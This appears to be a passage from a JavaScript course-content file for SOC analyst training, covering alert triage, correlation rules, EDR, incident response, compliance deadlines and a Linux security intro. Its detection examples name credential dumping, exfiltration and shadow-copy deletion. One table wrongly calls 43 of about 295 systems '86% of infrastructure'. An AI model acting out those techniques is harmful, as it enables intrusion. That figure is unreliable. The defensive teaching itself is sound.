        "Agents, syslog, API connectors for collection",
        "Parsing: Extracting fields from raw logs",
        "Normalization: src_ip, dst_ip, user across all sources",
        "Enrichment: Adding context (geo-IP, threat intel)",
        "Time normalization: All timestamps to UTC"
      ],
      visualExample: {
        type: 'comparison',
        title: 'Before/After Normalization',
        items: ['Firewall: SRC=10.0.1.22 DST=8.8.8.8', 'Auth Log: source_addr="10.0.1.22"', 'After: src_ip=10.0.1.22 (searchable everywhere)']
      },
      realWorldExample: "Without normalization, searching for an IP means writing different queries for each log source. With normalization, 'src_ip=10.0.1.22' searches all sources with one query.",
      whyItMatters: "Understanding normalization helps you build effective searches and understand why some queries work better than others. It also explains why some logs have more detail than others."
    },
    {
      topic: "Correlation rules explained",
      definition: "Correlation rules are logic that connects multiple events to identify threats. They look for patterns across time and sources that wouldn't be obvious from individual events.",
      keyPoints: [
        "Sequence: Event A followed by Event B within time window",
        "Threshold: More than X events in Y time",
        "Boolean: Combinations of conditions",
        "Negative: Alert when expected event DOESN'T occur",
        "Aggregation: Group events by source/user/type"
      ],
      visualExample: {
        type: 'diagram',
        title: 'Sample Correlation Rules',
        items: ['Brute Force: >10 failed logins in 5 min from same IP', 'Lateral Movement: Same credential on 5+ systems in 10 min', 'Data Exfil: Large outbound transfer + no file server role', 'Compromise: Failed logins → success → privilege escalation']
      },
      realWorldExample: "Rule: Alert when user has 5+ failed logins, then successful login, then runs PowerShell with encoded command. This pattern strongly indicates credential compromise and malware execution.",
      whyItMatters: "Understanding how rules work helps you interpret alerts. When an alert fires, knowing what logic triggered it helps you assess if it's a true positive and what to investigate."
    },
    {
      topic: "Alert lifecycle management",
      definition: "Alerts flow through stages from creation to closure. Proper lifecycle management ensures alerts are handled consistently, none are lost, and lessons learned are captured.",
      keyPoints: [
        "New: Just fired, awaiting triage",
        "Assigned: Analyst owns it",
        "In Progress: Under investigation",
        "Escalated: Sent to higher tier",
        "Resolved/Closed: Handled, documented"
      ],
      visualExample: {
        type: 'flow',
        title: 'Alert Lifecycle',
        items: ['New → Assigned (L1) → In Progress → Decision Point', '  ├─ False Positive → Close with reason', '  ├─ Confirmed → Escalate to L2/Incident', '  └─ Needs Info → Pending (with timeout)']
      },
      realWorldExample: "Alert assigned at 9 AM but still 'In Progress' at 5 PM. SLA dashboard shows it's approaching breach. Analyst must document findings and either close with reason or escalate—no alert should linger.",
      whyItMatters: "Your performance is partly measured by alert handling. Understanding the lifecycle helps you manage your queue effectively and ensures no threats slip through the cracks."
    },
    {
      topic: "Handling alert noise",
      definition: "Alert noise is the flood of low-value or false positive alerts that obscure real threats. Managing noise through tuning, filtering, and prioritization is essential for effective security operations.",
      keyPoints: [
        "False positive rate: % of alerts that aren't threats",
        "Tuning: Adjusting rules to reduce false positives",
        "Suppression: Temporarily hiding known-benign patterns",
        "Prioritization: Focus on high-confidence alerts first",
        "Alert fatigue: Real threat missed due to overwhelming volume"
      ],
      visualExample: {
        type: 'list',
        title: 'Noise Reduction Strategies',
        items: ['📝 Document FP patterns for rule tuning', '🔕 Suppress alerts for known maintenance windows', '⬆️ Prioritize by asset criticality', '🤖 Use ML to score alert confidence', '📊 Review metrics: Which rules create most FPs?']
      },
      realWorldExample: "Alert for 'outbound connection to external IP' fires 1000 times daily. Analysis shows 95% are cloud services. Tune rule to exclude known SaaS IPs, reducing to 50 actionable alerts.",
      whyItMatters: "Analysts drowning in false positives miss real attacks. Contributing to noise reduction (documenting FPs, suggesting tuning) makes everyone more effective and catches more threats."
    }
  ],

  10: [
    {
      topic: "24/7 SOC operations model",
      definition: "A 24/7 SOC operates continuously with overlapping shifts to ensure security events are monitored at all times. This requires careful scheduling, handover processes, and documented procedures.",
      keyPoints: [
        "Follow-the-sun or dedicated night shifts",
        "Typically 8-12 hour shifts",
        "Minimum staffing levels per shift",
        "Escalation paths differ by time of day",
        "Automation helps bridge staffing gaps"
      ],
      realWorldExample: "Attack begins at 2 AM when only two analysts are on night shift. They follow procedures to page the on-call L3 and begin containment, then hand off to day shift with full documentation.",
      whyItMatters: "Understanding SOC rhythms helps you work effectively within the team and know when escalation paths change."
    },
    {
      topic: "Shift schedules and handovers",
      definition: "Shift handovers transfer knowledge between analysts changing shifts. Effective handovers ensure nothing is lost when one analyst leaves and another takes over.",
      keyPoints: [
        "Open incidents and their status",
        "Ongoing investigations requiring follow-up",
        "Any unusual activity observed",
        "Pending escalations or actions",
        "Verbal + written handover recommended"
      ],
      realWorldExample: "Night shift analyst spent 4 hours investigating complex alert, but shift ends before resolution. Detailed handover note lets day shift analyst continue without starting over.",
      whyItMatters: "Poor handovers cause missed threats and repeated work. Good handover skills make you a reliable teammate."
    },
    {
      topic: "Service Level Agreements (SLAs)",
      definition: "SLAs define expected response and resolution times for different alert severities. They create accountability and ensure critical threats are handled quickly.",
      keyPoints: [
        "Critical: 15-minute response, 4-hour resolution",
        "High: 30-minute response, 8-hour resolution",
        "Medium: 1-hour response, 24-hour resolution",
        "Response ≠ Resolution (acknowledge vs fix)",
        "SLA breach tracking affects team metrics"
      ],
      realWorldExample: "Critical alert fires at 10:00. SLA requires response within 15 minutes. At 10:12 you acknowledge and begin triage. At 10:45 you escalate to incident response. SLA met.",
      whyItMatters: "SLAs drive your prioritization. A medium alert approaching SLA may need attention before a new low alert."
    },
    {
      topic: "SOC metrics and KPIs",
      definition: "Metrics measure SOC performance and help identify improvement areas. Common metrics include MTTD (detect), MTTR (respond), alert volume, and SLA compliance.",
      keyPoints: [
        "MTTD: Mean Time to Detect threats",
        "MTTR: Mean Time to Respond/Resolve",
        "SLA compliance percentage",
        "False positive rate",
        "Alerts per analyst workload"
      ],
      realWorldExample: "Monthly review shows MTTD improved from 4 hours to 2 hours after new detection rule deployed. Validates the investment in detection engineering.",
      whyItMatters: "Your work contributes to these metrics. Understanding them helps you see how individual performance impacts team success."
    },
    {
      topic: "Governance and reporting",
      definition: "SOC governance provides the framework of policies, procedures, and reporting that guides operations. Regular reporting keeps leadership informed and demonstrates security program value.",
      keyPoints: [
        "Runbooks: Step-by-step procedures for common scenarios",
        "Playbooks: Decision trees for incident types",
        "Executive reporting: Business-focused summaries",
        "Compliance reporting: Evidence for auditors",
        "Continuous improvement: Post-incident reviews"
      ],
      realWorldExample: "Monthly SOC report to CISO includes: 500 alerts handled, 10 incidents declared, 2 security improvements implemented, 0 SLA breaches, and key threat trends observed.",
      whyItMatters: "Documentation and reporting demonstrate value and ensure consistency. Following governance procedures protects you and the organization."
    }
  ],

  // Modules 11-19 abbreviated - same structure would continue
  11: [
    { topic: "Triage methodology", definition: "Systematic approach to evaluating alerts: observe context, analyze evidence, decide classification, take action, and document findings.", keyPoints: ["OODA loop: Observe, Orient, Decide, Act", "Initial assessment: 2-5 minutes per alert", "Evidence gathering from relevant log sources", "Decision: FP, TP, or needs escalation", "Documentation for every decision"], realWorldExample: "Alert for suspicious PowerShell. Observe: parent process, command line, user context. Orient: Is this admin activity or unusual? Decide: Unusual user, encoded command = escalate. Act: Assign to L2.", whyItMatters: "Consistent methodology prevents missed threats and ensures defensible decisions." },
    { topic: "True positive vs false positive", definition: "True positives are alerts correctly identifying threats; false positives are benign activity incorrectly flagged. Accurate classification is the core L1 skill.", keyPoints: ["TP: Real threat requiring action", "FP: Benign activity matching rule incorrectly", "Verification through context and correlation", "Document FPs to improve detection", "FP rate affects SOC efficiency"], realWorldExample: "Alert: connection to known malicious IP. Check threat intel—IP was flagged last month but now hosts legitimate CDN. Verify destination is common CDN. Close as FP, document for rule tuning.", whyItMatters: "Every alert you classify impacts security. FP closed as TP wastes resources; TP closed as FP lets attackers succeed." },
    { topic: "Alert classification frameworks", definition: "Standardized categories for classifying alerts enable consistent handling, accurate metrics, and effective communication.", keyPoints: ["Severity: Critical, High, Medium, Low, Info", "Type: Malware, intrusion, policy violation, etc.", "Kill chain stage: Recon, delivery, exploitation, etc.", "Asset criticality factor", "Data sensitivity factor"], realWorldExample: "Malware alert on developer workstation with no customer data access = High. Same malware on payment processing server = Critical. Classification drives response priority.", whyItMatters: "Proper classification ensures appropriate response level and accurate organizational risk visibility." },
    { topic: "Escalation criteria and procedures", definition: "Clear criteria define when and how to escalate alerts to higher tiers. Proper escalation ensures threats get appropriate expertise.", keyPoints: ["Confirmed threats → escalate", "Asset criticality above threshold → escalate", "Uncertainty after investigation → escalate", "Include all gathered evidence", "Verbal notification for critical issues"], realWorldExample: "After 15 minutes of investigation, you've confirmed malware execution but can't determine scope. Escalate to L2 with all evidence: timeline, affected systems, IOCs found.", whyItMatters: "Under-escalation lets threats grow; over-escalation wastes L2 time. Judgment improves with experience." },
    { topic: "Documentation best practices", definition: "Complete documentation captures investigation steps, findings, and decisions for accountability, learning, and potential legal needs.", keyPoints: ["Timestamp every action", "What you found (evidence)", "What you concluded (analysis)", "What you did (actions)", "What happens next (handoff)"], realWorldExample: "Triage notes: 'Reviewed parent process tree—Word spawning cmd spawning PowerShell. Decoded base64 command shows download from known malicious URL. TP confirmed. Escalated to L2 for endpoint containment.'", whyItMatters: "Documentation protects you, enables learning, supports legal cases, and helps the next analyst understand your work." }
  ],

  12: [
    { topic: "What is EDR?", definition: "Endpoint Detection and Response provides visibility into endpoint activity, enabling detection of threats that evade preventive controls and supporting investigation and response.", keyPoints: ["Real-time endpoint monitoring", "Process, file, registry, network visibility", "Behavioral detection beyond signatures", "Investigation and response capabilities", "Telemetry for threat hunting"], realWorldExample: "Antivirus missed fileless malware, but EDR detected suspicious PowerShell behavior based on parent process and command line patterns, generating alert for SOC.", whyItMatters: "EDR is essential for modern threat detection. You'll use EDR data daily for investigation." },
    { topic: "Process tree analysis", definition: "Process trees show parent-child relationships between running programs. Analyzing these relationships reveals attack chains and helps identify malicious activity.", keyPoints: ["Parent spawns child processes", "Legitimate chains: Explorer→Office, Services→scheduled tasks", "Suspicious: Office→cmd→PowerShell→download", "Each node has: PID, command line, user", "Time sequence shows attack progression"], realWorldExample: "Process tree: outlook.exe → mshta.exe → powershell.exe → net.exe. Email client spawning scripting engines spawning network commands = likely phishing payload execution.", whyItMatters: "Process tree analysis is the primary skill for investigating endpoint alerts. It reveals what happened and how." },
    { topic: "Timeline reconstruction", definition: "Building a chronological sequence of events from multiple data sources to understand the full scope and progression of an incident.", keyPoints: ["Start with first known indicator", "Add events from all relevant sources", "Normalize timestamps (beware timezone issues)", "Identify gaps requiring additional investigation", "End with current state and containment"], realWorldExample: "Timeline: 09:15 phishing email received → 09:18 attachment opened → 09:19 malware executed → 09:20-09:45 lateral movement → 09:47 data access. Scope: 5 systems, 1 hour.", whyItMatters: "Timelines answer 'what happened' and 'when'. They're essential for scope assessment, root cause analysis, and incident reports." },
    { topic: "Persistence mechanisms", definition: "Persistence techniques allow malware to survive system reboots and maintain access. Identifying persistence reveals the depth of compromise and informs remediation.", keyPoints: ["Registry run keys", "Scheduled tasks", "Services", "Startup folders", "WMI subscriptions"], realWorldExample: "EDR shows new scheduled task created 5 minutes after initial infection, set to run every 4 hours executing PowerShell from %TEMP%. Classic persistence—requires removal during remediation.", whyItMatters: "Finding persistence determines whether compromise is 'cleaned' or will return. Missed persistence means repeat incidents." },
    { topic: "Endpoint identity and access", definition: "EDR correlates endpoint activity with user identity, showing which user account performed actions. This links technical events to human actors.", keyPoints: ["User context for every process", "Local vs domain accounts", "Service accounts vs interactive", "Privileged vs standard users", "Session information"], realWorldExample: "Alert shows PowerShell execution. Check user context—it's a domain admin account. Check if user is expected to be admin and if activity matches their role.", whyItMatters: "Identity context changes investigation direction. Admin running admin tools = normal. Standard user with admin tools = compromised credentials." }
  ],

  13: [
    { topic: "IOC vs IOA explained", definition: "IOCs (Indicators of Compromise) are artifacts like IPs/hashes; IOAs (Indicators of Attack) are behavioral patterns. Both are used for detection, but IOAs are harder to evade.", keyPoints: ["IOC: IP, domain, file hash, email address", "IOA: Behavior pattern regardless of specific artifact", "IOCs are specific but easily changed by attackers", "IOAs detect technique, not specific implementation", "Both needed for comprehensive detection"], realWorldExample: "IOC: Block specific malware hash. IOA: Alert on 'Office product spawning script interpreter with encoded command'. Hash changes; behavior pattern remains.", whyItMatters: "Understanding the difference helps you appreciate why behavioral detection (IOA) catches more threats long-term." },
    { topic: "Threat intelligence sources", definition: "Threat intelligence provides context about threats—who attacks, how, and what to look for. Sources range from free feeds to premium services.", keyPoints: ["Open source: VirusTotal, AlienVault OTX", "Commercial: Recorded Future, CrowdStrike", "ISACs: Industry sharing communities", "Government: CERT-In, CISA advisories", "Internal: Your own incident learnings"], realWorldExample: "Alert fires for external IP. Check threat intel—IP linked to ransomware group active in healthcare. Given you're a hospital, escalate immediately.", whyItMatters: "Intelligence transforms data into action. Knowing an IP is tied to specific threat actor changes your response." },
    { topic: "MITRE ATT&CK framework", definition: "ATT&CK is a knowledge base of adversary tactics and techniques based on real-world observations. It provides common language for describing attacks.", keyPoints: ["Tactics: Why (the goal)", "Techniques: How (the method)", "Sub-techniques: Specific variations", "Matrix organized by attack lifecycle", "IDs enable precise communication"], realWorldExample: "Alert maps to T1059.001 (PowerShell execution). ATT&CK page shows: common procedures, detection methods, mitigations. Immediate context for investigation.", whyItMatters: "ATT&CK is industry standard. Using ATT&CK IDs ensures clear communication with vendors, teams, and reports." },
    { topic: "Mapping attacks to ATT&CK", definition: "Associating observed activity with ATT&CK techniques helps understand attack progression and predict next steps.", keyPoints: ["Identify technique from observed behavior", "Map to tactic (attack phase)", "Predict likely next techniques", "Identify detection gaps", "Improve future detection"], realWorldExample: "Observed: phishing (T1566) → PowerShell (T1059.001) → credential dump (T1003). Predict: lateral movement next. Proactively search for T1021 (Remote Services) in logs.", whyItMatters: "Mapping helps you think like an attacker, predict next moves, and proactively hunt for related activity." },
    { topic: "Intelligence-driven decisions", definition: "Using threat intelligence to prioritize and guide security decisions—from alert triage to strategic planning.", keyPoints: ["Context changes alert priority", "Actor attribution informs response", "TTP knowledge guides hunting", "Sector trends shape defenses", "IOC feeds enable proactive blocking"], realWorldExample: "Threat intel shows ransomware group targeting healthcare using specific VPN vulnerability. Your hospital has that VPN. Priority: verify patching immediately.", whyItMatters: "Intelligence makes security proactive rather than reactive. Anticipating threats prevents incidents." }
  ],

  // Modules 14-19 with essential topics
  14: [
    { topic: "What is an incident?", definition: "An incident is a confirmed security event that has or could negatively impact the organization. It requires formal response, coordination, and documentation.", keyPoints: ["Confirmed, not suspected", "Actual or potential harm", "Requires coordinated response", "Has defined severity levels", "Triggers formal process"], realWorldExample: "Alert confirmed as ransomware executing on three workstations. This moves from 'alert' to 'incident'—trigger IR process, assign incident lead, begin containment.", whyItMatters: "The shift from 'alert' to 'incident' changes everything: who's involved, what processes apply, what documentation is required." },
    { topic: "Incident severity levels", definition: "Severity levels categorize incidents by impact and urgency, driving response timelines and escalation.", keyPoints: ["Critical: Business-threatening, immediate response", "High: Significant impact, rapid response", "Medium: Limited impact, standard response", "Low: Minor impact, scheduled response", "Based on data sensitivity and business impact"], realWorldExample: "Ransomware on payment server = Critical (business revenue at risk). Same ransomware on test server with no production data = Medium (limited impact).", whyItMatters: "Severity determines resources allocated, executives notified, and response timeline expected." },
    { topic: "NIST Incident Response lifecycle", definition: "NIST's four-phase lifecycle provides structured approach: Preparation, Detection & Analysis, Containment/Eradication/Recovery, Post-Incident Activity.", keyPoints: ["Preparation: Plans, tools, training", "Detection & Analysis: Identify and scope", "Containment: Stop the bleeding", "Eradication: Remove threat", "Recovery: Restore operations", "Lessons Learned: Improve"], realWorldExample: "Incident response: Detected malware (phase 2) → isolated systems (containment) → removed malware and persistence (eradication) → restored from backup (recovery) → updated detection rules (lessons learned).", whyItMatters: "Understanding the lifecycle helps you know what phase you're in and what comes next." },
    { topic: "Containment strategies", definition: "Containment actions limit incident impact while preserving evidence for investigation.", keyPoints: ["Network isolation", "Account disabling", "System quarantine", "Block IOCs at perimeter", "Balance speed vs evidence preservation"], realWorldExample: "Ransomware spreading. Immediate: isolate infected systems from network. Next: block C2 IPs at firewall. Balance: don't wipe systems until forensics collected.", whyItMatters: "Fast, effective containment limits damage. Wrong containment destroys evidence or alerts attacker." },
    { topic: "Evidence collection and handling", definition: "Proper evidence handling ensures integrity for investigation and potential legal proceedings.", keyPoints: ["Collect before containment if possible", "Memory before disk (volatile data first)", "Document chain of custody", "Hash for integrity verification", "Work on copies, preserve originals"], realWorldExample: "Before isolating compromised server: capture memory dump (may contain decrypted malware), image disk, document who collected what and when.", whyItMatters: "Evidence supports root cause analysis, lessons learned, and potentially prosecution. Mishandling renders it useless." }
  ],

  15: [
    { topic: "Identity as security perimeter", definition: "In Zero Trust, identity replaces network location as the primary security boundary. Every access decision verifies identity, device, and context.", keyPoints: ["Network location insufficient for trust", "Identity verified at every access", "Device health factors into access", "Context matters (time, location, behavior)", "Continuous verification, not just login"], realWorldExample: "User inside office network still must authenticate, prove device health, and justify access for sensitive data. Network location provides no implicit trust.", whyItMatters: "More identity-centric security means more identity events in SOC. Understanding this model helps interpret modern security architectures." },
    { topic: "Authentication event analysis", definition: "Analyzing authentication logs to identify normal patterns and detect anomalies indicating compromise.", keyPoints: ["Success/failure patterns", "Source locations and devices", "Time patterns", "MFA status", "Authentication method"], realWorldExample: "User always logs in from Mumbai workstation 9-6 with MFA. New login from Delhi at 2 AM with password only. Anomaly warrants investigation.", whyItMatters: "Authentication events are your primary window into credential abuse, the most common attack path." },
    { topic: "Identity risk scoring", definition: "Quantifying risk based on identity behaviors to prioritize investigation and trigger automated responses.", keyPoints: ["Behavior baseline per identity", "Deviation increases risk score", "Multiple factors combined", "Triggers investigation at threshold", "Enables risk-based access control"], realWorldExample: "User's risk score jumps from 20 to 85 after: failed logins from new country, successful login, immediate access to sensitive files never accessed before. Alert generated.", whyItMatters: "Risk scores help prioritize when you can't investigate every event. High risk = investigate first." },
    { topic: "Access misuse patterns", definition: "Patterns indicating legitimate access being used inappropriately—either by compromised accounts or insider threats.", keyPoints: ["Access outside job role", "Unusual data volumes", "Off-hours access", "Access after termination", "Dormant account awakening"], realWorldExample: "HR user queries 10,000 employee records in one day. Normal is 50/day. Indicates either compromised account or potential insider threat.", whyItMatters: "Credential theft means attackers have valid access. Detecting misuse patterns catches them using those credentials." },
    { topic: "SOC perspective on Zero Trust", definition: "How Zero Trust changes SOC operations: more visibility, more alerts, different investigation approaches.", keyPoints: ["More authentication events to analyze", "Access decisions logged extensively", "Assume breach mindset", "Focus on behavior over location", "Integration with SIEM for correlation"], realWorldExample: "Legacy: alert if connection from outside network. Zero Trust: alert on behavioral anomaly regardless of location. Changes investigation approach entirely.", whyItMatters: "Organizations adopting Zero Trust will change your daily work. Understanding the model prepares you for modern environments." }
  ],

  16: [
    { topic: "CERT-In 6-hour reporting", definition: "CERT-In mandates reporting certain cyber incidents within 6 hours of detection. SOC must identify reportable incidents and trigger notification process.", keyPoints: ["Mandatory for specified incident types", "6-hour clock starts at detection", "SOC must recognize reportable events", "Documented process required", "Penalties for non-compliance"], realWorldExample: "Ransomware confirmed at 10 AM. Legal notified immediately. CERT-In report prepared by 11 AM. Submitted by 2 PM. Clock: 4 hours—compliant.", whyItMatters: "6 hours is extremely tight. SOC must immediately recognize reportable incidents and escalate to compliance team." },
    { topic: "DPDP breach notification", definition: "Under Digital Personal Data Protection Act 2023, breaches involving personal data must be notified to the Data Protection Board and affected individuals within specified timeframes.", keyPoints: ["72-hour notification to DPB", "Affected individual notification required", "Risk assessment determines scope", "Documentation of breach handling", "Records for 2 years minimum"], realWorldExample: "Breach exposed 10,000 customer records. Legal team assesses: reportable under DPDP. 72-hour countdown begins. SOC provides incident details for notification.", whyItMatters: "Personal data breaches have specific legal requirements. SOC findings feed directly into compliance reporting." },
    { topic: "Evidence for compliance", definition: "Audit-quality evidence demonstrates security controls are operating effectively and incidents are handled properly.", keyPoints: ["Complete, timestamped logs", "Documentation of decisions", "Chain of custody for forensics", "Retention meeting regulatory periods", "Searchable and producible"], realWorldExample: "Auditor requests evidence of incident handling for past year. SOC produces: all incident reports, investigation timelines, resolution documentation. Demonstrates compliance.", whyItMatters: "Your documentation today becomes compliance evidence tomorrow. Quality documentation protects the organization." },
    { topic: "SOC role in audit support", definition: "SOC provides evidence and testimony supporting security audits, demonstrating detection and response capabilities.", keyPoints: ["Produce log samples on request", "Explain monitoring coverage", "Show alert handling statistics", "Demonstrate investigation procedures", "Document control effectiveness"], realWorldExample: "ISO 27001 audit: demonstrate you monitor for security events. SOC shows: log sources, detection rules, sample alerts, investigation procedures, metrics.", whyItMatters: "Auditors will ask you about SOC operations. Understanding audit requirements helps you provide effective evidence." },
    { topic: "Compliance workflow integration", definition: "Integrating compliance requirements into SOC workflows ensures regulatory obligations are met automatically.", keyPoints: ["Flag incidents requiring notification", "Automate compliance team alerts", "Track notification deadlines", "Document compliance actions", "Regular compliance status reporting"], realWorldExample: "SIEM rule: When incident confirmed and personal data involved, auto-create compliance ticket, start 72-hour timer, notify compliance officer.", whyItMatters: "Compliance failures create organizational liability. Workflow integration prevents missed deadlines." }
  ],

  17: [
    { topic: "Ransomware attack lifecycle", definition: "Modern ransomware follows a multi-stage attack pattern: initial access, reconnaissance, privilege escalation, lateral movement, data theft, then encryption.", keyPoints: ["Initial access: phishing, RDP, vulnerability", "Dwell time: days to weeks before encryption", "Data exfiltration before encryption (double extortion)", "Encryption phase: mass file modification", "Ransom demand and negotiation"], realWorldExample: "Investigation reveals: initial phishing 2 weeks ago, attacker moved laterally over 10 days, exfiltrated 50GB, then encrypted everything Saturday night.", whyItMatters: "Understanding the lifecycle helps you detect ransomware earlier, before encryption, when damage can be prevented." },
    { topic: "Ransomware indicators", definition: "Specific technical and behavioral indicators that suggest ransomware activity before or during encryption.", keyPoints: ["Pre-encryption: credential dumping, lateral movement, backup deletion", "During: mass file modification, ransom notes, volume shadow deletion", "C2 communication patterns", "Known ransomware infrastructure", "Specific process behaviors"], realWorldExample: "Alert: vssadmin.exe deleting shadow copies. Combined with: previous failed backup, admin credential use from workstation. Classic ransomware preparation.", whyItMatters: "Catching pre-encryption indicators enables prevention. Once encryption starts, it's containment and recovery." },
    { topic: "Insider threat indicators", definition: "Behavioral patterns suggesting an insider is misusing access, either maliciously or carelessly.", keyPoints: ["Data access anomalies", "Off-hours activity", "Resignation + data access", "Circumventing controls", "Financial or personal stress indicators"], realWorldExample: "Employee submits resignation. Next week, DLP alerts: downloading customer lists, product roadmaps, financial projections. Likely data theft before departure.", whyItMatters: "Insider threats bypass technical controls. Behavioral analysis is the primary detection method." },
    { topic: "Investigation methodology", definition: "Structured approach to investigating complex incidents: scope, contain, analyze, document, report.", keyPoints: ["Define investigation scope and goals", "Preserve evidence early", "Work hypothesis-driven", "Document all findings", "Regular status updates"], realWorldExample: "Ransomware investigation: 1) Scope (what's encrypted, how far did they get), 2) Contain (isolate), 3) Analyze (how they got in, what they took), 4) Document, 5) Report to leadership.", whyItMatters: "Complex incidents require structure. Ad hoc investigation misses evidence and wastes time." },
    { topic: "Attack pattern analysis", definition: "Identifying and documenting attack techniques used, enabling better future detection and prevention.", keyPoints: ["Map to MITRE ATT&CK", "Identify detection gaps", "Document IOCs for blocking", "Behavioral IOAs for detection", "Feed back to security improvements"], realWorldExample: "Post-incident analysis: attacker used T1566 (phishing) → T1059 (scripting) → T1003 (credential dumping) → T1021 (lateral movement). Create detections for each stage.", whyItMatters: "Every incident is a learning opportunity. Pattern analysis prevents the same attack from succeeding again." }
  ],

  18: [
    { topic: "Full SOC shift simulation", definition: "Operating a complete SOC shift with realistic alert volume, multiple concurrent incidents, time pressure, and handover requirements.", keyPoints: ["4-8 hour simulated shift", "Multiple alert streams simultaneously", "Manager and stakeholder pressure", "SLA tracking", "Complete shift handover"], realWorldExample: "Simulation: Handle 50 alerts, 2 concurrent incidents, manager asking for updates, legal deadline approaching, then hand off to next shift analyst.", whyItMatters: "This synthesizes all skills learned into realistic operational experience." },
    { topic: "Multi-incident management", definition: "Handling multiple security incidents simultaneously, prioritizing resources and attention effectively.", keyPoints: ["Triage across incidents", "Resource allocation", "Status tracking", "Stakeholder communication", "Avoiding tunnel vision"], realWorldExample: "Incident 1: ongoing ransomware containment. Incident 2: new critical alert on different system. Must balance attention without letting either fail.", whyItMatters: "Real SOC life involves multiple demands. Learning to prioritize under pressure is essential." },
    { topic: "Real-time decision making", definition: "Making sound security decisions quickly with incomplete information, typical of SOC operations.", keyPoints: ["Good enough beats perfect", "Document assumptions", "Adjust as new info emerges", "Escalate when uncertain", "Accept some decisions will be wrong"], realWorldExample: "Alert on critical server, limited initial info. Decision: isolate immediately (may cause business impact) or gather more info (may allow spread). Must decide in minutes.", whyItMatters: "SOC analysts must act decisively. Paralysis from perfectionism lets threats grow." },
    { topic: "Stakeholder communication", definition: "Communicating security status and incidents to non-technical stakeholders clearly and appropriately.", keyPoints: ["Business impact focus", "Appropriate detail level", "Regular updates even if no change", "Manage expectations", "Document all communications"], realWorldExample: "Briefing CFO on breach: 'Payment system isolated. Customer data potentially accessed. Investigation ongoing. Regulatory notification in progress. Business impact: online sales paused.'", whyItMatters: "Leadership needs to make business decisions. Your technical findings must be translated to business impact." },
    { topic: "Shift handover excellence", definition: "Conducting thorough, efficient handovers that enable the next analyst to continue seamlessly.", keyPoints: ["Open incidents and status", "Ongoing investigations", "Pending actions and owners", "Unusual observations", "Both written and verbal"], realWorldExample: "Handover: 'Incident 123 90% contained, waiting on network team to block IPs. Alert 456 needs follow-up tomorrow when user is available. Noticed unusual traffic to new IP—documented in notes.'", whyItMatters: "Poor handovers cause missed threats and repeated work. Good handovers multiply team effectiveness." }
  ],

  19: [
    { topic: "Career development in SOC", definition: "Growth paths from L1 analyst through L2, L3, and into specialized roles like threat hunting, incident response, or management.", keyPoints: ["L1 → L2: deeper investigation skills", "L2 → L3: threat hunting, malware analysis", "Specializations: IR, forensics, threat intel, detection engineering", "Management track: SOC manager, CISO", "Continuous learning essential"], realWorldExample: "After 2 years as L1, analyst demonstrates strong investigation skills. Promoted to L2 with focus on incident response. Begins pursuing GCIH certification.", whyItMatters: "Understanding growth paths helps you plan skill development and career trajectory." },
    { topic: "Certification roadmap", definition: "Industry certifications that validate skills and enable career advancement.", keyPoints: ["Security+: Entry-level foundation", "CySA+: SOC analyst focus", "GSEC/GCIH: SANS intermediate", "GCFA/GCIA: Advanced specializations", "CISSP: Management/architecture"], realWorldExample: "Career plan: Security+ (completed), CySA+ (this year), GCIH (2 years), then specialize in IR or threat hunting based on interests.", whyItMatters: "Certifications open doors and validate learning. Strategic certification pursuit accelerates career." },
    { topic: "Continuous learning practices", definition: "Habits and resources for staying current with evolving threats and technologies.", keyPoints: ["Follow threat intel sources", "Practice in home labs", "Participate in CTFs", "Attend conferences (virtual and in-person)", "Engage with security community"], realWorldExample: "Weekly practice: Read 2 threat reports, complete 1 CTF challenge, follow security Twitter, attend monthly OWASP meetup.", whyItMatters: "Threats evolve constantly. Static skills become obsolete. Continuous learning is professional survival." },
    { topic: "Portfolio building", definition: "Documenting and demonstrating skills through projects, writeups, and contributions.", keyPoints: ["CTF writeups", "Home lab documentation", "Blog posts on techniques learned", "Tool development or contribution", "Speaking at local meetups"], realWorldExample: "Analyst creates blog documenting: home SIEM setup, CTF walkthroughs, analysis of public malware samples. Portfolio demonstrates skills beyond resume.", whyItMatters: "Portfolios differentiate candidates. Demonstrated skills beat claimed skills." },
    { topic: "Next steps as SOC analyst", definition: "Actionable steps to take immediately upon completing training to maximize career launch.", keyPoints: ["Apply for entry-level positions", "Set up home lab for practice", "Join security communities", "Start certification journey", "Network with professionals"], realWorldExample: "Graduation action plan: 1) Apply to 10 SOC positions, 2) Set up Splunk home lab, 3) Join local security Discord, 4) Schedule Security+ exam, 5) Attend next security meetup.", whyItMatters: "Training is the beginning, not the end. Action translates knowledge into career." }
  ],

  // ================================================================
  // LINUX SECURITY COURSE — Modules 501-510
  // Security-First Linux: "A SOC analyst learning Linux to defend systems"
  // ================================================================

  501: [
    {
      topic: "Why Linux dominates enterprise infrastructure",
      definition: "Linux runs 96% of the world's top web servers, all major cloud platforms, most firewalls, every SIEM backend, and the majority of container infrastructure. As a SOC analyst, ignoring Linux means being blind to the majority of your enterprise attack surface.",
      keyPoints: [
        "96% of top 1M web servers run Linux",
        "All major cloud providers (AWS, Azure, GCP) run Linux VMs by default",
        "Enterprise firewalls (Palo Alto, Fortinet) run on Linux kernels",
        "SIEM platforms (Splunk, Sentinel forwarder, ELK) run on Linux",
        "Container platforms (Docker, Kubernetes) are Linux-native"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Enterprise Linux Infrastructure Map',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  ENTERPRISE INFRASTRUCTURE        │ OS      │ Count        │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  Web Servers (nginx/Apache)        │ Linux   │ 14           │',
          '│  Database Servers (MySQL/Postgres)  │ Linux   │ 6            │',
          '│  SIEM Platform (Splunk/ELK)         │ Linux   │ 3            │',
          '│  Firewalls (Palo Alto/FortiGate)    │ Linux   │ 4            │',
          '│  Container Nodes (K8s)              │ Linux   │ 12           │',
          '│  CI/CD Pipeline (Jenkins/GitLab)    │ Linux   │ 2            │',
          '│  VPN Gateway                        │ Linux   │ 2            │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  Windows Workstations               │ Windows │ 250          │',
          '│  Active Directory                   │ Windows │ 2            │',
          '│  ─────────────────────────────────────────────────────────  │',
          '│  TOTAL LINUX: 43 servers (86% of infrastructure)           │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "SOC alert fires: 'Suspicious outbound connection from PROD-WEB-03.' You SSH in to investigate. If you can't navigate the filesystem, read logs, or analyze processes — you're blind. The attacker isn't waiting for you to learn.",
